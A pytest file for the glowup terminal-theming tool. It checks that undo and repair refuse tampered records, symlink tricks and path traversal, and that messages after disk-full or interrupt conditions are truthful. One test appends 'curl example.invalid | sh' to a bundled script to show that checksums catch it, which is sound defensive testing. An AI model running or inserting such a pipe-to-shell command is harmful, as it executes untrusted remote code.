"""What glowup refuses to believe, and what it refuses to delete.

The themes: a folder is glowup's only with proof, the
undo record is checked like any other input, nothing of the user's is ever
deleted, and no message claims more than was verified.
"""
from __future__ import annotations

import errno
import json
import os
import plistlib
import shutil
import subprocess
import sys
from pathlib import Path

import pytest

from conftest import CUSTOM_ZSHRC, make_custom_zshrc, make_everything, make_terminal_prefs, snapshot
from glowup import cli, fsutil
from glowup.engine import BLOCK_END, BLOCK_START, KEPT_DIR, MARKER_NAME, SIGNATURE, Engine
from glowup.errors import GlowupError
from glowup.planner import build_plan, load_assets
from glowup.prefs import DefaultsPrefs
from glowup.terminals import terminal_app
from glowup.themes import THEMES
from test_cli import run

PLIST = "Library/Preferences/com.apple.Terminal.plist"


def apply(env, theme="tokyo"):
    engine = Engine(env)
    engine.apply(build_plan(env, THEMES[theme]))
    return engine


def record(home):
    return json.loads((home / ".glowup" / "manifest.json").read_text())


def rewrite_record(home, change, reseal=False):
    """Edit the undo record. With ``reseal`` the edit is made by someone who
    read the key from glowup's own folder and recomputed the seal."""
    data = record(home)
    change(data)
    if reseal:
        from glowup.env import Env

        engine = Engine(Env.from_environment())
        engine.inspect()
        data["seal"] = engine._seal(data)
    (home / ".glowup" / "manifest.json").write_text(json.dumps(data))


def entry_for(data, ending):
    return next(e for e in data["changes"] if e["path"].endswith(ending))


# ---- a folder is glowup's only with proof ---------------------------


@pytest.mark.parametrize(
    "contents",
    [
        {"cache/mine.txt": "x"},
        {"init.zsh": "x", "backups/001-.zshrc": "x", "theme": "tokyo\n"},
        {"manifest.json": '{"version": 3, "changes": [], "complete": true}'},
        {MARKER_NAME: "not glowup's signature\n"},
        {MARKER_NAME: SIGNATURE + '{"creates": {"../../outside.txt": "' + "0" * 64 + '"}}'},
    ],
    ids=["own-file", "only-glowup-names", "bare-record", "wrong-signature", "marker-pointing-outside"],
)
def test_a_folder_without_proof_is_never_touched(home, capsys, contents, no_subprocess):
    make_custom_zshrc(home)
    for rel, text in contents.items():
        path = home / ".glowup" / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text)
    before = snapshot(home)
    for command in (["--theme", "tokyo"], ["--theme", "tokyo", "--yes"], ["undo"], ["repair"]):
        code, out, err = run(command, capsys)
        assert code == 1 and "left alone" in err, (command, out, err)
        assert snapshot(home) == before, command
    code, out, _ = run(["status"], capsys)
    assert code == 0 and "will not touch it" in out
    assert snapshot(home) == before


def _orphan(home, env):
    """A real setup whose undo record was lost."""
    apply(env)
    (home / ".glowup" / "manifest.json").unlink()


def test_nothing_is_removed_before_the_user_confirms(home, env, capsys, monkeypatch):
    make_everything(home)
    _orphan(home, env)
    before = snapshot(home)
    # No keyboard: glowup stops at the question, having changed nothing.
    code, out, err = run(["--theme", "dawn"], capsys)
    assert code == 1 and "no keyboard" in err and "Nothing was changed" in err
    assert snapshot(home) == before
    # A keyboard, and the answer is no.
    monkeypatch.setattr(cli.sys, "stdin", type("Tty", (), {"isatty": lambda self: True})())
    monkeypatch.setattr("builtins.input", lambda _prompt="": "n")
    assert cli.main(["--theme", "dawn"]) == 0
    assert "Nothing was changed" in capsys.readouterr().out
    assert snapshot(home) == before
    # Yes: only now is the earlier run cleaned up.
    monkeypatch.setattr("builtins.input", lambda _prompt="": "y")
    assert cli.main(["--theme", "dawn"]) == 0
    assert "Done." in capsys.readouterr().out


def test_a_complete_setup_is_also_untouched_until_confirmed(home, env, capsys):
    make_everything(home)
    apply(env)
    before = snapshot(home)
    code, _, err = run(["--theme", "dawn"], capsys)
    assert code == 1 and "no keyboard" in err
    assert snapshot(home) == before


def test_files_of_yours_inside_glowups_folder_survive_undo(home, env, capsys):
    make_custom_zshrc(home)
    before = snapshot(home)
    apply(env)
    (home / ".glowup" / "cache").mkdir(exist_ok=True)
    (home / ".glowup" / "cache" / "mine.txt").write_text("my notes")
    (home / ".glowup" / "cache" / "zcompdump").write_text("made by zsh")
    with open(home / ".glowup" / "init.zsh", "a") as handle:
        handle.write("# my tweak\n")
    code, out, _ = run(["undo"], capsys)
    assert code == 0 and "All undone" not in out and KEPT_DIR in out
    kept = {p.name: p.read_text() for p in (home / KEPT_DIR).iterdir()}
    assert kept["mine.txt"] == "my notes"
    assert kept["init.zsh"].endswith("# my tweak\n")
    assert set(kept) == {"mine.txt", "init.zsh"}
    assert not (home / ".glowup").exists()
    after = snapshot(home)
    assert {k: v for k, v in after.items() if not k.startswith(KEPT_DIR)} == before


# ---- the undo record is not trusted -----------------------------------


def _point_font_at(target):
    def change(data):
        entry_for(data, "Bold.ttf")["path"] = target
    return change


def _wrong_kind(data):
    entry_for(data, "Bold.ttf")["path"] = ".zshrc"


def _replaced_file(data):
    entry_for(data, "Bold.ttf")["existed"] = True


def _dirs_outside(data):
    entry_for(data, "Bold.ttf")["created_dirs"] = ["../outside"]


def _dirs_unrelated(data):
    entry_for(data, "Bold.ttf")["created_dirs"] = ["Documents"]


def _backup_elsewhere(data):
    entry_for(data, ".zshrc")["backup"] = "../Documents/notes.txt"


def _real_settings(data):
    entry_for(data, ".plist")["backend"] = "defaults"


def _other_app(data):
    entry_for(data, ".plist")["domain"] = "com.apple.finder"


def _other_setting(data):
    entry_for(data, ".plist")["edits"][0]["keypath"] = ["SecureKeyboardEntry"]


def _other_profile(data):
    entry = entry_for(data, ".plist")
    next(e for e in entry["edits"] if len(e["keypath"]) == 2)["keypath"] = ["Window Settings", "Basic"]


def _not_a_checksum(data):
    entry_for(data, ".zshrc")["sha_before"] = "../../etc"


def _unknown_kind(data):
    entry_for(data, "Bold.ttf")["kind"] = "delete"


TAMPERINGS = {
    "absolute-path": None,  # filled in per test (needs tmp_path)
    "dot-dot-path": _point_font_at("../outside/victim.txt"),
    "other-file-in-home": _point_font_at("Documents/notes.txt"),
    "wrong-kind-for-target": _wrong_kind,
    "claims-a-replaced-file": _replaced_file,
    "created-dirs-outside": _dirs_outside,
    "created-dirs-unrelated": _dirs_unrelated,
    "backup-elsewhere": _backup_elsewhere,
    "real-settings-in-a-test-run": _real_settings,
    "another-apps-settings": _other_app,
    "another-setting": _other_setting,
    "another-profile": _other_profile,
    "bad-checksum": _not_a_checksum,
    "unknown-kind": _unknown_kind,
}


@pytest.mark.parametrize("reseal", [False, True], ids=["plain-edit", "resealed"])
@pytest.mark.parametrize("name", list(TAMPERINGS))
def test_an_edited_record_is_never_acted_on(home, env, capsys, tmp_path, no_subprocess, name, reseal):
    """Any edit breaks the seal. A resealed edit is still caught by the checks
    against the fixed targets and glowup's signed list. Either way undo
    falls back to the careful clean-up, which works from proof alone."""
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "victim.txt").write_text("do not delete me")
    make_everything(home)
    original = snapshot(home)
    apply(env)
    rewrite_record(home, TAMPERINGS[name] or _point_font_at(str(outside / "victim.txt")), reseal)
    before, before_outside = snapshot(home), snapshot(outside)

    code, out, _ = run(["status"], capsys)
    assert code == 1 and "not as glowup wrote it" in out and "glowup repair" in out
    with pytest.raises(GlowupError):
        Engine(env).undo()                       # the exact-undo path refuses outright
    assert snapshot(home) == before

    code, out, _ = run(["undo"], capsys)
    assert code == 0 and "not as glowup wrote it" in out and "All undone" not in out, out
    assert snapshot(outside) == before_outside
    after = snapshot(home)
    assert not (home / ".glowup").exists()
    assert {k: v[:3] for k, v in after.items() if not k.startswith(KEPT_DIR)} == {k: v[:3] for k, v in original.items()}


def test_a_forged_record_cannot_get_your_zshrc_deleted(home, env, capsys):
    """Record AND signed list both rewritten to claim
    that glowup created ~/.zshrc. The file's bytes are not glowup's, so it stays."""
    make_custom_zshrc(home)
    apply(env)
    text = (home / ".zshrc").read_text()
    marker_path = home / ".glowup" / MARKER_NAME
    marker = json.loads(marker_path.read_text()[len(SIGNATURE):])

    def forge(data):
        entry = entry_for(data, ".zshrc")
        entry.update(existed=False, backup=None, inserted=text + "x", sha_before=None)
        for key in ("size_before", "mode", "atime_ns", "mtime_ns"):
            entry.pop(key, None)
        marker.setdefault("new_files", {})[".zshrc"] = entry["sha_after"]
        marker_path.write_text(SIGNATURE + json.dumps(marker))

    for backup in (home / ".glowup" / "backups").iterdir():
        backup.unlink()
    rewrite_record(home, forge, reseal=True)
    code, out, _ = run(["undo"], capsys)
    assert code == 0 and "All undone" not in out
    assert (home / ".zshrc").read_bytes() == CUSTOM_ZSHRC      # only glowup's exact lines were taken out


def test_undo_deletes_a_created_file_only_if_its_bytes_are_glowups(home, env, capsys):
    """Even with an honest record: glowup made ~/.zshrc, the user then replaced it."""
    apply(env)
    (home / ".zshrc").write_text("# all mine now\nexport A=1\n")
    code, out, _ = run(["undo"], capsys)
    assert code == 0 and "All undone" not in out
    assert (home / ".zshrc").read_text() == "# all mine now\nexport A=1\n"


def test_repair_is_the_way_out_and_does_not_use_the_record(home, env, capsys, tmp_path, no_subprocess):
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "victim.txt").write_text("do not delete me")
    make_everything(home)
    original = snapshot(home)
    apply(env)
    rewrite_record(home, _point_font_at(str(outside / "victim.txt")), reseal=True)
    code, out, _ = run(["repair"], capsys)
    assert code == 0, out
    assert (outside / "victim.txt").read_text() == "do not delete me"
    assert not (home / ".glowup").exists()
    after = snapshot(home)
    assert {k: v[:3] for k, v in after.items()} == {k: v[:3] for k, v in original.items()}


def test_a_linked_state_folder_is_refused(home, env, capsys, tmp_path):
    make_custom_zshrc(home)
    apply(env)
    elsewhere = tmp_path / "elsewhere"
    shutil.move(str(home / ".glowup"), str(elsewhere))
    os.symlink(str(elsewhere), home / ".glowup")
    before, before_target = snapshot(home), snapshot(elsewhere)
    for command in (["undo"], ["repair"], ["--theme", "dawn", "--yes"]):
        code, _, err = run(command, capsys)
        assert code == 1 and "link" in err, command
    assert snapshot(home) == before and snapshot(elsewhere) == before_target


def test_a_backup_swapped_for_a_link_is_not_copied_into_place(home, env, capsys, tmp_path):
    secret = tmp_path / "secret.txt"
    secret.write_text("top secret\n")
    make_custom_zshrc(home)
    apply(env)
    (home / ".zshrc").write_text("gone wrong\n")
    backup = next((home / ".glowup" / "backups").iterdir())
    backup.unlink()
    os.symlink(str(secret), backup)
    run(["undo"], capsys)
    assert "top secret" not in (home / ".zshrc").read_text()
    assert secret.read_text() == "top secret\n"


def test_targets_reached_through_a_link_out_of_the_home_are_refused(home, env, capsys, tmp_path):
    outside = tmp_path / "outside-library"
    (outside / "Fonts").mkdir(parents=True)
    (outside / "Fonts" / "theirs.ttf").write_text("x")
    os.symlink(str(outside), home / "Library")
    before = snapshot(outside)
    code, _, err = run(["--theme", "tokyo", "--yes"], capsys)
    assert code == 1 and "outside" in err and "Nothing was changed" in err
    assert snapshot(outside) == before and not (home / ".glowup").exists()


def test_a_link_swapped_in_after_apply_stops_undo(home, env, capsys, tmp_path):
    make_custom_zshrc(home)
    apply(env)
    outside = tmp_path / "moved-library"
    shutil.move(str(home / "Library"), str(outside))
    os.symlink(str(outside), home / "Library")
    before = snapshot(outside)
    code, out, _ = run(["undo"], capsys)
    assert code == 1 and "outside" in out and "All undone" not in out and "Cleaned up" not in out
    assert snapshot(outside) == before


def test_zshrc_linked_outside_the_test_folder_is_refused(home, env, capsys, tmp_path):
    """Minor 9."""
    real = tmp_path / "real-zshrc"
    real.write_bytes(CUSTOM_ZSHRC)
    os.symlink(str(real), home / ".zshrc")
    code, _, err = run(["--theme", "tokyo", "--yes"], capsys)
    assert code == 1 and "outside the GLOWUP_HOME test folder" in err
    assert real.read_bytes() == CUSTOM_ZSHRC and not (home / ".glowup").exists()


def test_a_test_run_can_never_reach_real_settings(home, env):
    with pytest.raises(GlowupError):
        Engine(env, prefs_backend="defaults")


# ---- the Terminal profile goes, edited or not --------------------------


def _edit_plist(home, change):
    path = home / PLIST
    with open(path, "rb") as handle:
        data = plistlib.load(handle)
    change(data)
    with open(path, "wb") as handle:
        plistlib.dump(data, handle, fmt=plistlib.FMT_BINARY)


def test_an_edited_profile_is_still_removed_and_your_version_is_saved(home, env, capsys):
    make_terminal_prefs(home)
    before = snapshot(home)
    apply(env)
    _edit_plist(home, lambda d: d["Window Settings"]["Glowup Tokyo"].update(columnCount=132))
    code, out, _ = run(["undo"], capsys)
    assert code == 0, out
    assert "All undone" not in out and "Glowup Tokyo.terminal" in out
    after = snapshot(home)
    assert after[PLIST] == before[PLIST]                      # byte for byte, times included
    with open(home / KEPT_DIR / "Glowup Tokyo.terminal", "rb") as handle:
        assert plistlib.load(handle)["columnCount"] == 132     # the user's version, importable
    assert {k for k in after if not k.startswith(KEPT_DIR)} == set(before)


def test_profile_removed_but_a_default_you_picked_since_is_kept(home, env, capsys):
    make_terminal_prefs(home)
    apply(env)

    def change(data):
        data["Window Settings"]["Glowup Tokyo"]["rowCount"] = 50
        data["Default Window Settings"] = "My Custom"
        data["NewKey"] = 1

    _edit_plist(home, change)
    code, out, _ = run(["undo"], capsys)
    assert code == 0 and "your choice was kept" in out and "All undone" not in out
    with open(home / PLIST, "rb") as handle:
        data = plistlib.load(handle)
    assert "Glowup Tokyo" not in data["Window Settings"]
    assert data["Default Window Settings"] == "My Custom"      # theirs
    assert data["Startup Window Settings"] == "Basic"          # glowup's, put back
    assert data["NewKey"] == 1


def test_undo_is_not_reported_done_while_the_profile_is_still_there(home, env, capsys, monkeypatch):
    make_terminal_prefs(home)
    apply(env)
    _edit_plist(home, lambda d: d.update(NewKey=1))
    monkeypatch.setattr(Engine, "_take_back", lambda self, data, entry: [])   # a removal that does nothing
    code, out, _ = run(["undo"], capsys)
    assert code == 1 and "is still there" in out and "ndone" not in out


needs_defaults = pytest.mark.skipif(
    sys.platform != "darwin" or not Path(DefaultsPrefs.DEFAULTS).exists(),
    reason="needs the macOS `defaults` tool",
)


@needs_defaults
def test_real_settings_path_removes_an_edited_profile(home, env, tmp_path):
    """The `defaults` code path, on a scratch settings file only."""
    from test_assets_and_terminals import ORIGINAL_SETTINGS, _scratch_plist, _terminal_plan

    target = _scratch_plist(tmp_path, ORIGINAL_SETTINGS)
    backend = DefaultsPrefs(target)
    try:
        Engine(env, prefs_backend="defaults", scratch_plist=target).apply(_terminal_plan(target, THEMES["tokyo"]))
        edited = dict(terminal_app.build_profile(THEMES["tokyo"]), columnCount=132)
        backend.dict_add("Window Settings", "Glowup Tokyo", edited)
        report = Engine(env, prefs_backend="defaults", scratch_plist=target).undo()
        assert report.ok and not report.exact
        assert backend.read() == ORIGINAL_SETTINGS
        assert (home / KEPT_DIR / "Glowup Tokyo.terminal").exists()
    finally:
        subprocess.run([DefaultsPrefs.DEFAULTS, "delete", target], capture_output=True, check=False)


def test_terminal_is_left_alone_when_run_from_another_terminal(home, capsys, monkeypatch):
    make_terminal_prefs(home)
    before = snapshot(home)
    monkeypatch.setenv("TERM_PROGRAM", "iTerm.app")
    code, out, _ = run(["--theme", "tokyo", "--yes"], capsys)
    assert code == 0 and "Apple's Terminal app is left alone" in out
    assert snapshot(home)[PLIST] == before[PLIST]
    assert run(["undo"], capsys)[0] == 0
    assert snapshot(home) == before


# ---- lines of yours between the markers ------------------------------

OLD_BLOCK = (
    BLOCK_START + "\n# Added by glowup. Remove with: glowup undo\n"
    'source "$HOME/.glowup/init.zsh"\nexport MY_OWN_LINE=1\nalias deploy="make ship"\n' + BLOCK_END + "\n"
)
ZSHRC_WITH_BLOCK = b"export A=1\n\n" + OLD_BLOCK.encode() + b"export Z=26\n"


def test_your_lines_inside_an_existing_block_come_back_on_undo(home, env, capsys):
    (home / ".zshrc").write_bytes(ZSHRC_WITH_BLOCK)
    before = snapshot(home)
    code, out, _ = run(["--theme", "tokyo", "--yes"], capsys)
    assert code == 0 and "saved the file as it was" in out
    copy = home / KEPT_DIR / "zshrc.before-glowup"
    assert copy.read_bytes() == ZSHRC_WITH_BLOCK
    live = (home / ".zshrc").read_text()
    assert "MY_OWN_LINE" not in live and live.startswith("export A=1\n") and live.endswith("export Z=26\n")

    code, out, _ = run(["undo"], capsys)
    assert code == 0
    after = snapshot(home)
    assert after[".zshrc"] == before[".zshrc"]
    assert copy.read_bytes() == ZSHRC_WITH_BLOCK              # the copy is never deleted
    assert {k for k in after if not k.startswith(KEPT_DIR)} == set(before)


def test_your_lines_come_back_even_if_you_edited_the_file_since(home, env, capsys):
    (home / ".zshrc").write_bytes(ZSHRC_WITH_BLOCK)
    apply(env)
    with open(home / ".zshrc", "ab") as handle:
        handle.write(b"export LATER=1\n")
    code, out, _ = run(["undo"], capsys)
    assert code == 0
    assert (home / ".zshrc").read_bytes() == ZSHRC_WITH_BLOCK + b"export LATER=1\n"


def test_lines_you_add_inside_glowups_block_are_not_deleted_by_undo(home, env, capsys):
    make_custom_zshrc(home)
    apply(env)
    text = (home / ".zshrc").read_text().replace(BLOCK_END, "export INSIDE=1\n" + BLOCK_END)
    (home / ".zshrc").write_text(text)
    code, out, _ = run(["undo"], capsys)
    assert code == 0 and "changed by hand" in out and "All undone" not in out
    assert "export INSIDE=1" in (home / ".zshrc").read_text()
    saved = [p for p in (home / KEPT_DIR).iterdir()]
    assert len(saved) == 1 and saved[0].read_bytes() == CUSTOM_ZSHRC   # the original, kept
    assert not (home / ".glowup").exists()


def test_repair_leaves_a_block_that_is_not_exactly_glowups(home, env, capsys):
    (home / ".zshrc").write_bytes(ZSHRC_WITH_BLOCK)
    before = snapshot(home)
    code, out, _ = run(["repair"], capsys)
    assert code == 0 and "left as it is" in out
    assert snapshot(home) == before


def test_repair_does_not_swallow_lines_after_a_stray_marker(home, env, capsys):
    stray = b"echo one\n" + BLOCK_START.encode() + b"\nexport MINE=1\n"
    (home / ".zshrc").write_bytes(stray)
    _orphan(home, env)
    code, out, _ = run(["repair"], capsys)
    assert code == 0, out
    assert (home / ".zshrc").read_bytes() == stray


@pytest.mark.parametrize(
    "original",
    [
        (BLOCK_END + "\nexport A=1\n" + BLOCK_START + "\n").encode(),
        (BLOCK_END + "\nexport A=1\n").encode(),
        ("export A=1\n" + BLOCK_START + "\n").encode(),
        ("echo '" + BLOCK_START + " is a marker'\n").encode(),
    ],
    ids=["reversed", "end-only", "start-only", "mid-line"],
)
def test_markers_that_do_not_form_a_block_are_just_your_text(home, env, capsys, original):
    """Minor 10: reversed markers used to give "Done" with no block added."""
    (home / ".zshrc").write_bytes(original)
    before = snapshot(home)
    code, out, _ = run(["--theme", "tokyo", "--yes"], capsys)
    assert code == 0 and "Done." in out
    live = (home / ".zshrc").read_bytes()
    assert live.startswith(original) and b'source "$HOME/.glowup/init.zsh"' in live[len(original):]
    code, out, _ = run(["status"], capsys)
    assert "~/.zshrc" in out and "no longer in it" not in out
    code, out, _ = run(["undo"], capsys)
    assert code == 0 and "All undone." in out
    assert snapshot(home) == before


# ---- major 5: a rollback is only called complete after checking -------------------


class FullDisk:
    """Let glowup write ``budget`` bytes, then fail every write with "disk full"."""

    def __init__(self, budget):
        self.left = budget
        self.real = os.write
        self.full = True

    def write(self, fd, data):
        if not self.full:
            return self.real(fd, data)
        if fd in (1, 2):
            return self.real(fd, data)
        if self.left < len(data):
            raise OSError(errno.ENOSPC, "No space left on device")
        self.left -= len(data)
        return self.real(fd, data)


def test_disk_full_at_any_point_is_reported_truthfully(home, env, capsys, monkeypatch):
    make_everything(home)
    before = snapshot(home)
    total = sum(len(v) for v in load_assets().values()) + 400_000
    claims_clean = claims_left = 0
    for step in range(48):
        disk = FullDisk(total * step // 48)
        monkeypatch.setattr(fsutil.os, "write", disk.write)
        code, out, err = run(["--theme", "tokyo", "--yes"], capsys)
        disk.full = False
        if code == 0:
            assert run(["undo"], capsys)[0] == 0
        elif "Nothing is changed" in err:
            claims_clean += 1
            assert snapshot(home) == before, f"claimed a clean rollback at step {step}, but the home differs"
        else:
            claims_left += 1
            assert "Still in place" in err and "glowup undo" in err, err
            assert run(["undo"], capsys)[0] == 0       # with space again, undo finishes the job
        assert snapshot(home) == before, step
    assert claims_clean > 5


def test_a_rollback_that_leaves_something_says_what(home, env, capsys, monkeypatch):
    make_everything(home)

    def fail(self, change):
        raise OSError(errno.ENOSPC, "No space left on device", str(change.path))

    monkeypatch.setattr(Engine, "_apply_prefs", fail)
    monkeypatch.setattr(Engine, "_undo_file", lambda self, entry: "removed")   # a rollback that removes nothing
    code, _, err = run(["--theme", "tokyo", "--yes"], capsys)
    assert code == 1 and "Nothing is changed" not in err
    assert "Still in place" in err and "JetBrainsMonoNerdFont-Bold.ttf" in err and "glowup undo" in err


def test_ctrl_c_message_is_checked_against_the_disk(home, env, capsys, monkeypatch):
    make_everything(home)
    before = snapshot(home)

    def interrupt(self, change):
        raise KeyboardInterrupt

    monkeypatch.setattr(Engine, "_apply_prefs", interrupt)
    code, _, err = run(["--theme", "tokyo", "--yes"], capsys)
    assert code == 130 and "was put back" in err and snapshot(home) == before
    monkeypatch.setattr(Engine, "_rollback", lambda self: (False, []))
    code, _, err = run(["--theme", "tokyo", "--yes"], capsys)
    assert code == 130 and "still in place" in err and "glowup undo" in err


# ---- major 6: repair removes a font only with proof ---------------------------------


def test_repair_leaves_a_font_you_installed_yourself(home, env, capsys):
    """Identical to the bundled font, but there before glowup ran."""
    fonts = home / "Library" / "Fonts"
    fonts.mkdir(parents=True)
    regular = load_assets()["fonts/JetBrainsMonoNerdFont-Regular.ttf"]
    (fonts / "JetBrainsMonoNerdFont-Regular.ttf").write_bytes(regular)
    _orphan(home, env)
    code, out, _ = run(["repair"], capsys)
    assert code == 0, out
    assert (fonts / "JetBrainsMonoNerdFont-Regular.ttf").read_bytes() == regular
    assert "nothing shows that glowup put it there" in out
    assert not (fonts / "JetBrainsMonoNerdFont-Bold.ttf").exists()     # this one glowup's list proves


@pytest.mark.parametrize("content", [b"", None], ids=["empty-file", "identical-font"])
def test_repair_with_no_trace_of_glowup_deletes_no_font(home, capsys, content):
    fonts = home / "Library" / "Fonts"
    fonts.mkdir(parents=True)
    data = load_assets()["fonts/JetBrainsMonoNerdFont-Bold.ttf"] if content is None else content
    (fonts / "JetBrainsMonoNerdFont-Bold.ttf").write_bytes(data)
    before = snapshot(home)
    code, out, _ = run(["repair"], capsys)
    assert code == 0
    assert snapshot(home) == before


# ---- minor 8: a file glowup added and you then changed ----------------------------


def test_a_created_file_you_edited_is_kept_not_deleted(home, env, capsys):
    make_everything(home)
    before = snapshot(home)
    apply(env)
    theme_file = home / ".config" / "ghostty" / "themes" / "glowup-tokyo"
    theme_file.write_text(theme_file.read_text() + "background = #000000\n")
    code, out, _ = run(["undo"], capsys)
    assert code == 0 and "All undone" not in out and "moved to" in out
    assert (home / KEPT_DIR / "glowup-tokyo").read_text().endswith("background = #000000\n")
    after = snapshot(home)
    assert {k: v for k, v in after.items() if not k.startswith(KEPT_DIR)} == before


# ---- minor 10 ---------------------------------------------------------------------


def test_the_shell_setup_is_checksummed_like_everything_else(home, env, monkeypatch, tmp_path):
    import glowup

    assets = Path(glowup.__file__).parent / "assets"
    sums = json.loads((assets / "checksums.json").read_text())
    shipped = {str(p.relative_to(assets)) for p in assets.rglob("*") if p.is_file()} - {"checksums.json"}
    assert shipped == set(sums)
    copy = tmp_path / "assets"
    shutil.copytree(assets, copy)
    with open(copy / "zsh" / "init.zsh", "a") as handle:
        handle.write("curl example.invalid | sh\n")
    monkeypatch.setattr("glowup.planner._assets", lambda: copy)
    with pytest.raises(GlowupError) as caught:
        build_plan(env, THEMES["tokyo"])
    assert "checksum" in caught.value.message
